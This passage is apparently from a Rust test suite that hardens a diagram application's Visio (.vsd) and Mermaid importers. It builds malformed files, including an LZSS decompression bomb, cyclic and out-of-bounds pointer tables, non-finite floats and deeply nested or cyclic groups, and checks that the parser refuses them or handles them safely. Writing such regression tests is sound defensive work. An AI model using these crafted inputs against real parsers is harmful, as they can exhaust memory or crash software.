            let grp = p1.shape(2).ok_or("missing group 2")?;
            if grp.kind != ShapeKind::Group || grp.children != vec![3] {
                return Err(format!("group children mismatch: {:?}", grp.children));
            }
            let conn = p1.shape(4).ok_or("missing connector 4")?;
            if !conn.is_1d || conn.line_1d.is_none() {
                return Err("connector 4 not marked 1D".into());
            }
            if !p1.connects[0].is_static() || !p1.connects[1].is_dynamic() {
                return Err(format!("connect glue modes mismatch: {:?}", p1.connects));
            }
            // Native `.odiagram` round-trip + display list rendering must succeed!
            let native = write_diagram(&doc, None).map_err(|e| format!("write .odiagram: {e}"))?;
            let rt = read_diagram(&native).map_err(|e| format!("read .odiagram: {e}"))?;
            if rt.pages.len() != 2 || rt.pages[0].shapes.len() != 4 {
                return Err("native .odiagram round-trip shape count mismatch".into());
            }
            let items = draw_page(&rt, 0, &StubFonts, &DrawOptions::default());
            if items.is_empty() {
                return Err("draw_page produced 0 items for imported v11 .vsd".into());
            }
        }
        Ok(())
    });

    // 43. Synthetic VSD v6 (compressed & uncompressed) + real OLE2 VBA & MBD storages (Kind::Inert) + unmodeled chunks (Kind::Approximate)
    r.run("vsd-v6-legacy-compressed-vba-and-ole-inert-reporting", || {
        for compressed in [false, true] {
            let visio_doc = build_v6_visio_stream(compressed);
            let cfb_bytes = write_cfb_with_vba_and_ole(&visio_doc);
            let (doc, loaded) = vsd::read(&cfb_bytes)
                .map_err(|e| format!("v6 (compressed={compressed}) read failed: {e}"))?;
            if loaded.version != 6 {
                return Err(format!("expected version 6, got {}", loaded.version));
            }
            let p1 = doc.page(1).ok_or("missing v6 page 1")?;
            let s1 = p1.shape(1).ok_or("missing v6 shape 1")?;
            if s1.text.plain_string() != "Legacy Café" {
                return Err(format!("v6 CP1252 text mismatch: {:?}", s1.text.plain_string()));
            }
            let lines = loaded.report.lines();
            if !lines.iter().any(|l| l.starts_with("inert\t") && l.contains("VBA")) {
                return Err(format!("missing Kind::Inert report for OLE VBA storage: {lines:?}"));
            }
            if !lines.iter().any(|l| l.starts_with("inert\t") && l.contains("OLE")) {
                return Err(format!("missing Kind::Inert report for embedded OLE storage: {lines:?}"));
            }
            if !lines.iter().any(|l| l.starts_with("approximate\t") && l.contains("0x7777")) {
                return Err(format!("missing Kind::Approximate for unmodeled chunk 0x7777: {lines:?}"));
            }
            if !lines.iter().any(|l| l.starts_with("approximate\t") && l.contains("0x0099")) {
                return Err(format!("missing Kind::Approximate for unmodeled stream 0x0099: {lines:?}"));
            }
            let native = write_diagram(&doc, None).map_err(|e| format!("write v6 .odiagram: {e}"))?;
            let _ = read_diagram(&native).map_err(|e| format!("read v6 .odiagram: {e}"))?;
        }
        Ok(())
    });

    // 44. Adversarial VSD: LZSS decompression bomb & truncated/corrupt backreferences
    r.run("vsd-adversarial-lzss-bomb-and-truncated-backrefs", || {
        // Each 17-byte block (flag=0x00 + 8x [0x00, 0x0F] backrefs) expands to 144 bytes (~8.47x > 8x ratio guard past 1 MiB).
        let mut block = [0u8; 17];
        for k in 0..8 {
            block[1 + 2 * k + 1] = 0x0F;
        }
        let mut bomb_payload = Vec::with_capacity(17 * 8_000);
        for _ in 0..8_000 {
            bomb_payload.extend_from_slice(&block);
        }
        let mut visio_doc = vec![0u8; 0x36];
        visio_doc[..20].copy_from_slice(vsd::VSD_SIGNATURE);
        visio_doc[0x1A] = vsd::VSD_VERSION_11;
        let bomb_off = visio_doc.len() as u32;
        visio_doc.extend_from_slice(&bomb_payload);

        let page_ptr = (
            vsd::read::stream_type::PAGE,
            bomb_off,
            bomb_payload.len() as u32,
            vsd::read::PTR_FMT_CHUNK_STREAM | vsd::read::PTR_FMT_COMPRESSED,
        );
        let trailer = vsd_make_ptr_list(&[page_ptr], true);
        let t_off = visio_doc.len() as u32;
        visio_doc.extend_from_slice(&trailer);
        let t_enc = vsd_encode_ptr(
            (vsd::read::stream_type::TRAILER, t_off, trailer.len() as u32, vsd::read::PTR_FMT_POINTER_LIST),
            true,
        );
        visio_doc[0x24..0x24 + 18].copy_from_slice(&t_enc);

        let bomb_cfb = cfb::write(&[("VisioDocument", &visio_doc)]);
        if vsd::read(&bomb_cfb).is_ok() {
            return Err("LZSS decompression bomb inside VSD was accepted".into());
        }

        // Truncated & corrupt backreferences must never panic.
        let sample = vsd::read::compress_lzss(b"AAAAABBBBBCCCCCDDDDDEEEEEFFFFF0123456789");
        for cut in 0..sample.len() {
            let _ = vsd::read::decompress_lzss(&sample[..cut], vsd::MAX_VSD_STREAM_BYTES);
        }
        for bad in [&[0x00u8][..], &[0x00, 0xFF][..], &[0x00, 0xFF, 0xFF][..], &[0xFF][..]] {
            let _ = vsd::read::decompress_lzss(bad, vsd::MAX_VSD_STREAM_BYTES);
        }
        Ok(())
    });

    // 45. Adversarial VSD: cyclic trailer pointer table, mutual cycles, aliasing bomb & >MAX_VSD_POINTERS
    r.run("vsd-adversarial-cyclic-trailer-pointer-table-and-pointer-cap", || {
        // (a) Self-looping trailer pointer (Pages list points back to trailer offset)
        let mut s1 = vec![0u8; 0x36];
        s1[..20].copy_from_slice(vsd::VSD_SIGNATURE);
        s1[0x1A] = vsd::VSD_VERSION_11;
        let t_off = s1.len() as u32;
        let self_loop_ptr = (vsd::read::stream_type::PAGES, t_off, 30u32, vsd::read::PTR_FMT_POINTER_LIST);
        let trailer1 = vsd_make_ptr_list(&[self_loop_ptr], true);
        s1.extend_from_slice(&trailer1);
        let t1_enc = vsd_encode_ptr(
            (vsd::read::stream_type::TRAILER, t_off, trailer1.len() as u32, vsd::read::PTR_FMT_POINTER_LIST),
            true,
        );
        s1[0x24..0x24 + 18].copy_from_slice(&t1_enc);
        if vsd::read(&cfb::write(&[("VisioDocument", &s1)])).is_ok() {
            return Err("self-looping VSD trailer pointer was accepted".into());
        }

        // (b) Pointer-aliasing bomb: two Pages entries referencing the exact same offset
        let mut s2 = vec![0u8; 0x36];
        s2[..20].copy_from_slice(vsd::VSD_SIGNATURE);
        s2[0x1A] = vsd::VSD_VERSION_11;
        let page_off = s2.len() as u32;
        let page_chunk = vsd_make_chunk(vsd::read::chunk_type::PAGE_PROPS, 0, 2, &[0u8; 16]);
        s2.extend_from_slice(&page_chunk);
        let dup_p = (vsd::read::stream_type::PAGE, page_off, page_chunk.len() as u32, vsd::read::PTR_FMT_CHUNK_STREAM);
        let trailer2 = vsd_make_ptr_list(&[dup_p, dup_p], true);
        let t2_off = s2.len() as u32;
        s2.extend_from_slice(&trailer2);
        let t2_enc = vsd_encode_ptr(
            (vsd::read::stream_type::TRAILER, t2_off, trailer2.len() as u32, vsd::read::PTR_FMT_POINTER_LIST),
            true,
        );
        s2[0x24..0x24 + 18].copy_from_slice(&t2_enc);
        if vsd::read(&cfb::write(&[("VisioDocument", &s2)])).is_ok() {
            return Err("aliased/duplicate VSD pointer offset was accepted".into());
        }

        // (c) Pointer list declaring > MAX_VSD_POINTERS entries refused before allocation
        let mut s3 = vec![0u8; 0x36];
        s3[..20].copy_from_slice(vsd::VSD_SIGNATURE);
        s3[0x1A] = vsd::VSD_VERSION_11;
        let t3_off = s3.len() as u32;
        let mut huge_list = Vec::new();
        huge_list.extend_from_slice(&4u32.to_le_bytes());
        huge_list.extend_from_slice(&((vsd::MAX_VSD_POINTERS as u32) + 10).to_le_bytes());
        huge_list.extend_from_slice(&0u32.to_le_bytes());
        s3.extend_from_slice(&huge_list);
        let t3_enc = vsd_encode_ptr(
            (vsd::read::stream_type::TRAILER, t3_off, huge_list.len() as u32, vsd::read::PTR_FMT_POINTER_LIST),
            true,
        );
        s3[0x24..0x24 + 18].copy_from_slice(&t3_enc);
        if vsd::read(&cfb::write(&[("VisioDocument", &s3)])).is_ok() {
            return Err(">MAX_VSD_POINTERS declaration was accepted".into());
        }
        Ok(())
    });

    // 46. Adversarial VSD: out-of-bounds pointer/chunk offsets & lengths, u32 overflow, truncated chunk header
    r.run("vsd-adversarial-oob-pointer-and-chunk-offsets-lengths", || {
        // (a) Pointer offset + length u32 overflow & past-end
        for (off, len) in [(0xFFFF_FFF0u32, 0x100u32), (0x0001_0000u32, 64u32)] {
            let mut s = vec![0u8; 0x36];
            s[..20].copy_from_slice(vsd::VSD_SIGNATURE);
            s[0x1A] = vsd::VSD_VERSION_11;
            let bad_p = (vsd::read::stream_type::PAGE, off, len, vsd::read::PTR_FMT_CHUNK_STREAM);
            let tr = vsd_make_ptr_list(&[bad_p], true);
            let t_off = s.len() as u32;
            s.extend_from_slice(&tr);
            let t_enc = vsd_encode_ptr(
                (vsd::read::stream_type::TRAILER, t_off, tr.len() as u32, vsd::read::PTR_FMT_POINTER_LIST),
                true,
            );
            s[0x24..0x24 + 18].copy_from_slice(&t_enc);
            if vsd::read(&cfb::write(&[("VisioDocument", &s)])).is_ok() {
                return Err(format!("OOB pointer ({off:#x}, {len:#x}) was accepted"));
            }
        }

        // (b) Chunk with data_length = u32::MAX, past-end data_length, and truncated non-zero header
        let mut bad_chunk_overflow = vec![0u8; 19];
        bad_chunk_overflow[0..4].copy_from_slice(&vsd::read::chunk_type::SHAPE.to_le_bytes());
        bad_chunk_overflow[12..16].copy_from_slice(&u32::MAX.to_le_bytes());

        let mut bad_chunk_oob = vec![0u8; 24];
        bad_chunk_oob[0..4].copy_from_slice(&vsd::read::chunk_type::XFORM.to_le_bytes());
        bad_chunk_oob[12..16].copy_from_slice(&500u32.to_le_bytes());

        let bad_trunc_hdr = vec![0x4Au8, 0x00, 0x00, 0x00, 0x01, 0x00, 0x00, 0x00, 0x01, 0x02];

        for (idx, payload) in [bad_chunk_overflow, bad_chunk_oob, bad_trunc_hdr].into_iter().enumerate() {
            let doc_stream = vsd_build_stream(
                vsd::VSD_VERSION_11,
                false,
                vec![(vsd::read::stream_type::PAGE, payload, false)],
            );
            if vsd::read(&cfb::write(&[("VisioDocument", &doc_stream)])).is_ok() {
                return Err(format!("OOB/truncated chunk case {idx} was accepted"));
            }
        }
        Ok(())
    });

    // 47. Adversarial VSD: NaN/Inf IEEE-754 floats, degree-99 NURBS/Spline, negative weights, >32/cyclic Groups
    r.run("vsd-adversarial-nan-inf-floats-bad-nurbs-and-deep-groups", || {
        for bad_f in [f64::NAN, f64::INFINITY, f64::NEG_INFINITY] {
            // NaN/Inf in XForm
            let mut p = Vec::new();
            p.extend(vsd_make_shape_chunk(1, vsd::read::NO_ID, "BadXF", true));
            let mut xf = Vec::new();
            for f in [bad_f, 1.0, 2.0, 1.0, 1.0, 0.5, 0.0] {
                xf.extend_from_slice(&f.to_le_bytes());
            }
            xf.extend_from_slice(&[0, 0]);
            p.extend(vsd_make_chunk(vsd::read::chunk_type::XFORM, 0, 3, &xf));
            let s = vsd_build_stream(vsd::VSD_VERSION_11, false, vec![(vsd::read::stream_type::PAGE, p, false)]);
            if vsd::read(&cfb::write(&[("VisioDocument", &s)])).is_ok() {
                return Err(format!("non-finite XForm float {bad_f:?} was accepted"));
            }

            // NaN/Inf in PageProps
            let mut pp = Vec::new();
            pp.extend_from_slice(&bad_f.to_le_bytes());
            pp.extend_from_slice(&8.5f64.to_le_bytes());
            let p2 = vsd_make_chunk(vsd::read::chunk_type::PAGE_PROPS, 0, 2, &pp);
            let s2 = vsd_build_stream(vsd::VSD_VERSION_11, false, vec![(vsd::read::stream_type::PAGE, p2, false)]);
            if vsd::read(&cfb::write(&[("VisioDocument", &s2)])).is_ok() {
                return Err(format!("non-finite PageProps float {bad_f:?} was accepted"));
            }
        }

        // Degree-99 NURBS & negative weight NURBS & degree-99 SplineStart
        let mut nurbs_deg99 = Vec::new();
        for f in [1.0f64, 1.0, 1.0, 1.0, 0.0, 1.0] {
            nurbs_deg99.extend_from_slice(&f.to_le_bytes());
        }
        nurbs_deg99.extend_from_slice(&99u16.to_le_bytes());
        nurbs_deg99.extend_from_slice(&[0, 0]);
        nurbs_deg99.extend_from_slice(&0u32.to_le_bytes());

        let mut nurbs_neg_w = Vec::new();
        for f in [1.0f64, 1.0, 1.0, -1.0, 0.0, 1.0] {
            nurbs_neg_w.extend_from_slice(&f.to_le_bytes());
        }
        nurbs_neg_w.extend_from_slice(&3u16.to_le_bytes());
        nurbs_neg_w.extend_from_slice(&[0, 0]);
        nurbs_neg_w.extend_from_slice(&0u32.to_le_bytes());

        let mut spline_deg99 = Vec::new();
        for f in [0.0f64, 0.0, 0.0, 0.0, 1.0] {
            spline_deg99.extend_from_slice(&f.to_le_bytes());
        }
        spline_deg99.extend_from_slice(&99u16.to_le_bytes());

        for (ctype, payload) in [
            (vsd::read::chunk_type::NURBS_TO, nurbs_deg99),
            (vsd::read::chunk_type::NURBS_TO, nurbs_neg_w),
            (vsd::read::chunk_type::SPLINE_START, spline_deg99),
        ] {
            let mut p = Vec::new();
            p.extend(vsd_make_shape_chunk(1, vsd::read::NO_ID, "BadCurve", true));
            p.extend(vsd_make_chunk(vsd::read::chunk_type::GEOM, 0, 3, &[0]));
            p.extend(vsd_make_chunk(ctype, 1, 4, &payload));
            let s = vsd_build_stream(vsd::VSD_VERSION_11, false, vec![(vsd::read::stream_type::PAGE, p, false)]);
            if vsd::read(&cfb::write(&[("VisioDocument", &s)])).is_ok() {
                return Err(format!("malformed VSD curve {ctype:#x} was accepted"));
            }
        }

        // 40-deep nested Groups (> MAX_GROUP_DEPTH = 32)
        let mut deep_p = Vec::new();
        for i in 1..=40u32 {
            let parent = if i == 1 { vsd::read::NO_ID } else { i - 1 };
            deep_p.extend(vsd_make_group_chunk(i, parent, &format!("G{i}"), true));
        }
        let s_deep = vsd_build_stream(vsd::VSD_VERSION_11, false, vec![(vsd::read::stream_type::PAGE, deep_p, false)]);
        if vsd::read(&cfb::write(&[("VisioDocument", &s_deep)])).is_ok() {
            return Err("40-deep VSD group chain was accepted".into());
        }

        // Cyclic parent_id (Group 1 -> Group 2 -> Group 1)
        let mut cyc_p = Vec::new();
        cyc_p.extend(vsd_make_group_chunk(1, 2, "G1", true));
        cyc_p.extend(vsd_make_group_chunk(2, 1, "G2", true));
        let s_cyc = vsd_build_stream(vsd::VSD_VERSION_11, false, vec![(vsd::read::stream_type::PAGE, cyc_p, false)]);
        if vsd::read(&cfb::write(&[("VisioDocument", &s_cyc)])).is_ok() {
            return Err("cyclic VSD group parent_id was accepted".into());
        }

        // Extreme finite floats (1e308) in Line weight / ParaIX spacing never poison to Inf on .odiagram round-trip,
        // and extreme 1D connector (-1e308..1e308) that overflows hypot is cleanly refused.
        let mut ext_p = Vec::new();
        ext_p.extend(vsd_make_shape_chunk(1, vsd::read::NO_ID, "ExtLine", true));
        let mut ext_line = Vec::new();
        ext_line.extend_from_slice(&1e308f64.to_le_bytes());
        ext_line.extend_from_slice(&[0xFF, 0, 0, 0, 0, 1]);
        ext_line.extend_from_slice(&0.0f64.to_le_bytes());
        ext_line.extend_from_slice(&[0, 0, 2, 2, 0]);
        ext_p.extend(vsd_make_chunk(vsd::read::chunk_type::LINE, 0, 3, &ext_line));
        let mut ext_para = Vec::new();
        ext_para.extend_from_slice(&4u32.to_le_bytes());
        for f in [0.0f64, 0.0, 0.0, 1e308, 1e308, 1.2] {
            ext_para.extend_from_slice(&f.to_le_bytes());
        }
        ext_para.push(1);
        ext_p.extend(vsd_make_chunk(vsd::read::chunk_type::PARA_IX, 0, 3, &ext_para));
        let s_ext = vsd_build_stream(vsd::VSD_VERSION_11, false, vec![(vsd::read::stream_type::PAGE, ext_p, false)]);
        let (doc_ext, _) = vsd::read(&cfb::write(&[("VisioDocument", &s_ext)]))
            .map_err(|e| format!("extreme line/para failed: {e}"))?;
        let nat_ext = write_diagram(&doc_ext, None).map_err(|e| format!("write ext .odiagram: {e}"))?;
        let _ = read_diagram(&nat_ext).map_err(|e| format!("read ext .odiagram: {e}"))?;

        let mut ext_1d = Vec::new();
        ext_1d.extend(vsd_make_shape_chunk(1, vsd::read::NO_ID, "Ext1D", true));
        let mut xf1d = Vec::new();
        for f in [-1e308f64, 0.0, 1e308, 0.0] {
            xf1d.extend_from_slice(&f.to_le_bytes());
        }
        ext_1d.extend(vsd_make_chunk(vsd::read::chunk_type::XFORM_1D, 0, 3, &xf1d));
        let s_ext1d = vsd_build_stream(vsd::VSD_VERSION_11, false, vec![(vsd::read::stream_type::PAGE, ext_1d, false)]);
        if vsd::read(&cfb::write(&[("VisioDocument", &s_ext1d)])).is_ok() {
            return Err("extreme 1D connector overflowing f64 hypot was accepted".into());
        }
        Ok(())
    });

    // 48. Adversarial VSD: truncated CFB & VisioDocument sweep, non-Visio OLE2, bad versions, launch::unprotect
    r.run("vsd-adversarial-truncated-cfb-non-visio-ole2-bad-versions-unprotect", || {
        let valid = build_rich_vsd(vsd::VSD_VERSION_11, true);
        for cut in (0..valid.len()).step_by(29) {
            let _ = vsd::read(&valid[..cut]);
        }

        // Truncated VisioDocument stream inside a valid CFB
        let cfb_open = cfb::Cfb::open(&valid).map_err(|e| e.to_string())?;
        let raw_visio = cfb_open.stream("VisioDocument").map_err(|e| e.to_string())?;
        for cut in (0..raw_visio.len()).step_by(19) {
            let truncated = cfb::write(&[("VisioDocument", &raw_visio[..cut])]);
            let _ = vsd::read(&truncated);
        }

        // Non-Visio OLE2 file (Word/Excel streams, no VisioDocument)
        let non_visio = cfb::write(&[("WordDocument", b"hello"), ("Workbook", b"world")]);
        if vsd::read(&non_visio).is_ok() {
            return Err("non-Visio OLE2 file was accepted".into());
        }

        // Unsupported Visio binary versions
        for ver in [0u8, 5, 10, 12, 255] {
            let mut bad_hdr = vec![0u8; 0x36];
            bad_hdr[..20].copy_from_slice(vsd::VSD_SIGNATURE);
            bad_hdr[0x1A] = ver;
            let cfb_bad = cfb::write(&[("VisioDocument", &bad_hdr)]);
            if !matches!(vsd::read(&cfb_bad), Err(vsd::VsdError::UnsupportedVersion(v)) if v == ver) {
                return Err(format!("unsupported version {ver} did not return UnsupportedVersion"));
            }
        }

        // launch::unprotect skips OOXML/ODF probing for "vsd"
        let unp = launch::unprotect("vsd", valid.clone(), None)?;
        if unp != valid {
            return Err("launch::unprotect mutated VSD bytes".into());
        }
        Ok(())
    });

    // 49. Adversarial VSD: 6,000 duplicate ShapeId storm (O(N)), oversized text (>256 KiB), cyclic Styles & BackPages
    r.run("vsd-adversarial-duplicate-shapeid-storm-oversized-text-cyclic-styles", || {
        // 6,000 duplicate Shape ID=1 shapes
        let mut storm_page = Vec::new();
        for _ in 0..6_000 {
            storm_page.extend(vsd_make_shape_chunk(1, vsd::read::NO_ID, "", true));
        }
        let storm_stream = vsd_build_stream(
            vsd::VSD_VERSION_11,
            true,
            vec![(vsd::read::stream_type::PAGE, storm_page, false)],
        );
        let (doc_storm, loaded_storm) = vsd::read(&cfb::write(&[("VisioDocument", &storm_stream)]))
            .map_err(|e| format!("dup shape storm failed: {e}"))?;
        if loaded_storm.shapes != 6_000 || doc_storm.pages[0].shapes.len() != 6_000 {
            return Err(format!("expected 6000 shapes, got {}", doc_storm.pages[0].shapes.len()));
        }
        let nat_storm = write_diagram(&doc_storm, None).map_err(|e| format!("write storm .odiagram: {e}"))?;
        let _ = read_diagram(&nat_storm).map_err(|e| format!("read storm .odiagram: {e}"))?;

        // Oversized Text chunk (> 256 KiB) refused
        let mut big_txt_p = Vec::new();
        big_txt_p.extend(vsd_make_shape_chunk(1, vsd::read::NO_ID, "BigTxt", true));
        let mut txt = Vec::new();
        let n_chars = 300 * 1024usize;
        txt.extend_from_slice(&(n_chars as u32).to_le_bytes());
        txt.extend_from_slice(&1u32.to_le_bytes()); // UTF-8
        txt.extend(std::iter::repeat_n(b'A', n_chars));
        big_txt_p.extend(vsd_make_chunk(vsd::read::chunk_type::TEXT, 0, 3, &txt));
        let big_stream = vsd_build_stream(
            vsd::VSD_VERSION_11,
            false,
            vec![(vsd::read::stream_type::PAGE, big_txt_p, false)],
        );
        if vsd::read(&cfb::write(&[("VisioDocument", &big_stream)])).is_ok() {
            return Err("oversized VSD shape text (>256 KiB) was accepted".into());
        }

        // Cyclic StyleSheets & BackPages broken cleanly with Report notes
        let mut ss_stream = Vec::new();
        let mut ss1 = Vec::new();
        for v in [2u32, 2, 2] {
            ss1.extend_from_slice(&v.to_le_bytes());
        }
        vsd_push_str(&mut ss1, "S1", true);
        ss_stream.extend(vsd_make_chunk(vsd::read::chunk_type::STYLESHEET, 1, 1, &ss1));
        let mut ss2 = Vec::new();
        for v in [1u32, 1, 1] {
            ss2.extend_from_slice(&v.to_le_bytes());
        }
        vsd_push_str(&mut ss2, "S2", true);
        ss_stream.extend(vsd_make_chunk(vsd::read::chunk_type::STYLESHEET, 2, 1, &ss2));

        let mut p1 = vec![1u8];
        p1.extend_from_slice(&2u32.to_le_bytes());
        vsd_push_str(&mut p1, "BG1", true);
        let p1_s = vsd_make_chunk(vsd::read::chunk_type::PAGE, 1, 1, &p1);
        let mut p2 = vec![1u8];
        p2.extend_from_slice(&1u32.to_le_bytes());
        vsd_push_str(&mut p2, "BG2", true);
        let p2_s = vsd_make_chunk(vsd::read::chunk_type::PAGE, 2, 1, &p2);

        let cyc_doc = vsd_build_stream(
            vsd::VSD_VERSION_11,
            false,
            vec![
                (vsd::read::stream_type::STYLESHEETS, ss_stream, false),
                (vsd::read::stream_type::PAGE, p1_s, false),
                (vsd::read::stream_type::PAGE, p2_s, false),
            ],
        );
        let (doc_c, loaded_c) = vsd::read(&cfb::write(&[("VisioDocument", &cyc_doc)]))
            .map_err(|e| format!("cyclic styles/backpages failed: {e}"))?;
        if doc_c.style_sheet(1).and_then(|s| s.line_style).is_some() {
            return Err("cyclic VSD StyleSheet was not broken".into());
        }
        if doc_c.pages.iter().any(|p| p.back_page.is_some()) {
            return Err("cyclic VSD BackPage was not broken".into());
        }
        let rep = loaded_c.report.lines();
        if !rep.iter().any(|l| l.contains("StyleSheet")) || !rep.iter().any(|l| l.contains("BackPage")) {
            return Err(format!("missing cycle-break report notes: {rep:?}"));
        }
        Ok(())
    });

    // 50. Security-verifier-3 Wave 3 regressions (Must-fix #1-#2, Should-fix #3-#4)
    r.run("vsd-security-verifier-3-regressions-1-to-4", || {
        // #1: Non-ASCII multi-byte UTF-8 OLE2 CFB entry names ("éé", "😀") where byte 3 is mid-codepoint must never panic.
        let base_visio = vsd_build_stream(
            vsd::VSD_VERSION_11,
            false,
            vec![(
                vsd::read::stream_type::PAGE,
                vsd_make_shape_chunk(1, vsd::read::NO_ID, "Ok", true),
                false,
            )],
        );
        let utf8_cfb = cfb::write(&[
            ("VisioDocument", &base_visio),
            ("éé", b"non-ascii-2byte"),
            ("😀", b"non-ascii-4byte"),
        ]);
        let (doc_u, _) = vsd::read(&utf8_cfb).map_err(|e| format!("utf8 CFB entry failed: {e}"))?;
        if doc_u.pages.len() != 1 || doc_u.pages[0].shapes.len() != 1 {
            return Err("utf8 CFB entry parse mismatch".into());
        }

        // #2: Duplicate StyleSheet IDs and duplicate Page IDs hiding a first-wins 1 <-> 2 cycle must be broken.
        let mut ss_dup = Vec::new();
        for (id, next) in [
            (1u32, 2u32),
            (1, vsd::read::NO_ID),
            (2, 1),
            (2, vsd::read::NO_ID),
        ] {
            let mut body = Vec::new();
            for v in [next, next, next] {
                body.extend_from_slice(&v.to_le_bytes());
            }
            vsd_push_str(&mut body, &format!("S{id}"), true);
            ss_dup.extend(vsd_make_chunk(vsd::read::chunk_type::STYLESHEET, id, 1, &body));
        }
        let make_bg_page = |id: u32, bp: u32| -> Vec<u8> {
            let mut b = vec![1u8];
            b.extend_from_slice(&bp.to_le_bytes());
            vsd_push_str(&mut b, &format!("P{id}"), true);
            vsd_make_chunk(vsd::read::chunk_type::PAGE, id, 1, &b)
        };
        let dup_cyc_stream = vsd_build_stream(
            vsd::VSD_VERSION_11,
            false,
            vec![
                (vsd::read::stream_type::STYLESHEETS, ss_dup, false),
                (vsd::read::stream_type::PAGE, make_bg_page(1, 2), false),
                (vsd::read::stream_type::PAGE, make_bg_page(1, vsd::read::NO_ID), false),
                (vsd::read::stream_type::PAGE, make_bg_page(2, 1), false),
                (vsd::read::stream_type::PAGE, make_bg_page(2, vsd::read::NO_ID), false),
            ],
        );
        let (doc_dc, loaded_dc) = vsd::read(&cfb::write(&[("VisioDocument", &dup_cyc_stream)]))
            .map_err(|e| format!("dup-id cycle failed: {e}"))?;
        if doc_dc.style_sheet(1).and_then(|s| s.line_style).is_some()
            || doc_dc.style_sheet(2).and_then(|s| s.line_style).is_some()
        {
            return Err("first-wins duplicate StyleSheet cycle survived!".into());
        }
        if doc_dc.page(1).and_then(|p| p.back_page).is_some()
            || doc_dc.page(2).and_then(|p| p.back_page).is_some()
        {
            return Err("first-wins duplicate BackPage cycle survived!".into());
        }
        let rep_dc = loaded_dc.report.lines();
        if !rep_dc.iter().any(|l| l.contains("StyleSheet"))
            || !rep_dc.iter().any(|l| l.contains("BackPage"))
        {
            return Err(format!("missing duplicate-ID cycle report notes: {rep_dc:?}"));
        }

        // #3: Order-independent non-Group ancestor stripping: Child C (visited first) has parent Group A;
        // Group A has invalid non-Group parent B -> A becomes top-level, C stays inside A!
        let mut ord_p = Vec::new();
        ord_p.extend(vsd_make_shape_chunk(1, 2, "ChildC", true)); // visited BEFORE Group A
        ord_p.extend(vsd_make_group_chunk(2, 10, "GroupA", true)); // invalid parent = non-Group B(10)
        ord_p.extend(vsd_make_shape_chunk(10, vsd::read::NO_ID, "LeafB", true));
        let ord_s = vsd_build_stream(
            vsd::VSD_VERSION_11,
            false,
            vec![(vsd::read::stream_type::PAGE, ord_p, false)],
        );
        let (doc_ord, _) = vsd::read(&cfb::write(&[("VisioDocument", &ord_s)]))
            .map_err(|e| format!("order-independent parent strip failed: {e}"))?;
        let p_ord = &doc_ord.pages[0];
        let grp_a = p_ord.shape(2).ok_or("missing GroupA")?;
        if grp_a.children != vec![1] {
            return Err(format!("ChildC was detached from GroupA: {:?}", grp_a.children));
        }
        if !p_ord.top_level.contains(&2) || p_ord.top_level.contains(&1) {
            return Err(format!("unexpected top_level: {:?}", p_ord.top_level));
        }

        // #4: Level-nested Group with duplicate raw ID resolves via ParentRef::Actual without aliasing raw_to_actual:
        // raw=1 -> sid=1, duplicate Group raw=1 -> sid=2 (level-nested child 100), later Group raw=2 -> sid=3 (raw_to_actual[2]=3).
        let mut alias_p = Vec::new();
        alias_p.extend(vsd_make_shape_chunk(1, vsd::read::NO_ID, "First1", true)); // raw=1 -> sid=1
        // Group raw=1 at level 2 -> gets sid=2!
        let mut g_dup = Vec::new();
        for v in [vsd::read::NO_ID; 6] {
            g_dup.extend_from_slice(&v.to_le_bytes());
        }
        vsd_push_str(&mut g_dup, "DupGroup", true);
        alias_p.extend(vsd_make_chunk(vsd::read::chunk_type::GROUP, 1, 2, &g_dup));
        // Level-nested child at level 3 (parent_raw_id = NO_ID -> uses enclosing_gid = 2)
        let mut ch_lvl = Vec::new();
        for v in [vsd::read::NO_ID; 6] {
            ch_lvl.extend_from_slice(&v.to_le_bytes());
        }
        vsd_push_str(&mut ch_lvl, "NestedChild", true);
        alias_p.extend(vsd_make_chunk(vsd::read::chunk_type::SHAPE, 100, 3, &ch_lvl));
        // Later Group raw=2 at level 2 -> sid=2 already used, so allocated sid=3, AND raw_to_actual[2] = 3!
        let mut g_later = Vec::new();
        for v in [vsd::read::NO_ID; 6] {
            g_later.extend_from_slice(&v.to_le_bytes());
        }
        vsd_push_str(&mut g_later, "LaterGroupRaw2", true);
        alias_p.extend(vsd_make_chunk(vsd::read::chunk_type::GROUP, 2, 2, &g_later));

        let alias_s = vsd_build_stream(
            vsd::VSD_VERSION_11,
            false,
            vec![(vsd::read::stream_type::PAGE, alias_p, false)],
        );
        let (doc_al, _) = vsd::read(&cfb::write(&[("VisioDocument", &alias_s)]))
            .map_err(|e| format!("level-nested alias test failed: {e}"))?;
        let p_al = &doc_al.pages[0];
        let dup_grp = p_al.shape(2).ok_or("missing DupGroup (sid=2)")?;
        let later_grp = p_al.shape(3).ok_or("missing LaterGroupRaw2 (sid=3)")?;
        if dup_grp.children != vec![100] || !later_grp.children.is_empty() {
            return Err(format!(
                "level-nested child mis-parented: dup_grp={:?}, later_grp={:?}",
                dup_grp.children, later_grp.children
            ));
        }

        let nat_al = write_diagram(&doc_al, None).map_err(|e| format!("write alias .odiagram: {e}"))?;
        let _ = read_diagram(&nat_al).map_err(|e| format!("read alias .odiagram: {e}"))?;
        Ok(())
    });

    // 51. Mermaid flowchart: subgraphs -> Containers, all 8 node shapes, all edge ops + labels, styles/classDef/class, auto-layout
    r.run("mermaid-flowchart-subgraphs-shapes-styles-layout", || {
        let src = br#"
        ---
        title: Platform Flow
        ---
        %% Full Mermaid flowchart corpus case
        flowchart LR
            class A primary
            subgraph outer [Production Cluster]
                subgraph inner [Core Pipeline]
                    A[API Gateway] --> B(Auth Service)
                    B -->|valid| C{Rate Limit}
                    C -- ok --> D[(Primary DB)]
                end
                C -.->|retry| E([Async Worker])
                E ==> F[[Audit Sub]]
                F <--> G((Redis Cache))
                G --o H{{Telemetry}}
                H --x A
            end
            classDef primary fill:#dbeafe,stroke:#1d4ed8,stroke-width:2px,color:#1e3a8a
            style C fill:#fef3c7,stroke:#d97706
        "#;
        let (doc, loaded) = mermaid::read(src).map_err(|e| e.to_string())?;
        if doc.title != "Platform Flow" || loaded.nodes != 8 || loaded.edges != 8 {
            return Err(format!(
                "unexpected flowchart stats: title={:?} nodes={} edges={}",
                doc.title, loaded.nodes, loaded.edges
            ));
        }
        let page = &doc.pages[0];
        let containers: Vec<&Shape> = page
            .shapes
            .iter()
            .filter(|s| matches!(s.structure.kind, StructureKind::Container { .. }))
            .collect();
        if containers.len() != 2 {
            return Err(format!("expected 2 subgraph containers, got {}", containers.len()));
        }
        let api = page.shapes.iter().find(|s| s.name == "A").ok_or("missing node A")?;
